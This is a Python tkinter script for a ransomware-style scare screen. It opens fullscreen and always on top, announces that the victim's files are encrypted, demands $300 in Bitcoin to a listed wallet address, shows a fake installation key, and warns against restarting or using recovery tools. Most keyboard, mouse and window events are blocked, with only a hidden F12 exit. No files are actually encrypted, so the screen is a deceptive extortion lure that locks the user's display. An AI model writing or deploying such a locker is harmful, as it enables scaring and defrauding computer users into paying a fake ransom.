import tkinter as tk

TOP_TEXT = """Ooops, your important files are encrypted."""

BOTTOM_TEXT = """All of your documents, photos, databases, and other important files have been encrypted.
This is a security warning. Your files are no longer accessible without the decryption key.

Attempts to recover your files using third-party software may result in permanent data loss.

We guarantee that you can recover your files safely and easily if you follow our instructions.

Immediate actions required:

1. Send $300 worth of Bitcoin to the following address: bc1qppvfyl9vtmnfs0w4fv6d3n44lgcj5447qvvacg

2. After sending, send your Bitcoin wallet ID and your personal installation key.
Your personal installation key: 7At2rd-2kiGH-yUQK0-3kqer-9B5t0-U2B0x-t2xjM-kd6sn

WARNING:
Do not attempt to restart, shut down, or use recovery tools.
Any incorrect action may result in permanent loss of all encrypted files.
This system has been locked to prevent unauthorized access.

System Information:
Operating System: Windows 11
Hostname: DESKTOP-PC66UAE
Session ID: 40e3fecd-7d4a-479b-b2cd-a8f10076b04e

Time of Encryption: 2026-6-26 14:25:55

To unlock your files, enter the decryption key below.
Incorrect key entries will be logged and may delay recovery.Key:
"""

def block_events(event=None):
    return "break"

def safe_exit(event=None):
    root.destroy()

root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")

# Ensure window stays on top of everything
root.wm_attributes("-topmost", True)

# Block all keyboard inputs
root.bind_all("<Key>", block_events)
root.bind_all("<F1>", block_events)
root.bind_all("<F2>", block_events)
root.bind_all("<F3>", block_events)
root.bind_all("<F4>", block_events)
root.bind_all("<F5>", block_events)
root.bind_all("<F6>", block_events)
root.bind_all("<F7>", block_events)
root.bind_all("<F8>", block_events)
root.bind_all("<F9>", block_events)
root.bind_all("<F10>", block_events)
root.bind_all("<F11>", block_events)
root.bind_all("<F12>", block_events)

# Block all window closing methods
root.protocol("WM_DELETE_WINDOW", block_events)
root.bind_all("<Alt-F4>", block_events)
root.bind_all("<Control-w>", block_events)
root.bind_all("<Control-F4>", block_events)
root.bind_all("<Control-Alt-F4>", block_events)

# Block all window management events
root.bind_all("<Button-1>", block_events)
root.bind_all("<Button-3>", block_events)
root.bind_all("<Motion>", block_events)
root.bind_all("<Configure>", block_events)
root.bind_all("<Map>", block_events)
root.bind_all("<Unmap>", block_events)

# Block all window manager events
root.bind_all("<Expose>", block_events)
root.bind_all("<Visibility>", block_events)
root.bind_all("<KeyPress>", block_events)
root.bind_all("<KeyRelease>", block_events)
root.bind_all("<ButtonPress>", block_events)
root.bind_all("<ButtonRelease>", block_events)

# Block specific key combinations that might allow escape
root.bind_all("<Alt-Tab>", block_events)

# Safe exit key
root.bind_all("<F12>", safe_exit)

FONT = ("Perfect DOS VGA 437", 15)

container = tk.Frame(root, bg="black")
container.pack(anchor="nw", fill="both", expand=True)

# First line
top_label = tk.Label(
    container,
    text=TOP_TEXT,
    bg="black",
    fg="red",
    font=FONT,
    justify="left",
    anchor="w"
)
top_label.pack(anchor="w", fill="x")

# Horizontal red line
divider = tk.Frame(
    container,
    bg="red",
    height=17
)
divider.pack(fill="x", pady=12)

# Rest of the message
bottom_label = tk.Label(
    container,
    text=BOTTOM_TEXT,
    bg="black",
    fg="red",
    font=FONT,
    justify="left",
    anchor="w"
)
bottom_label.pack(anchor="w", fill="x")

# Key input area with blinking cursor
key_frame = tk.Frame(container, bg="black")
key_frame.pack(anchor="w")

tk.Label(key_frame, text="Key:", bg="black", fg="red", font=FONT).pack(side="left")
key_entry = tk.Text(key_frame, width=30, height=1, bg="black", fg="red", font=FONT, highlightthickness=0, bd=0)
key_entry.pack(side="left")

# Set blinking cursor
key_entry.config(insertwidth=1, insertbackground="red")

root.mainloop()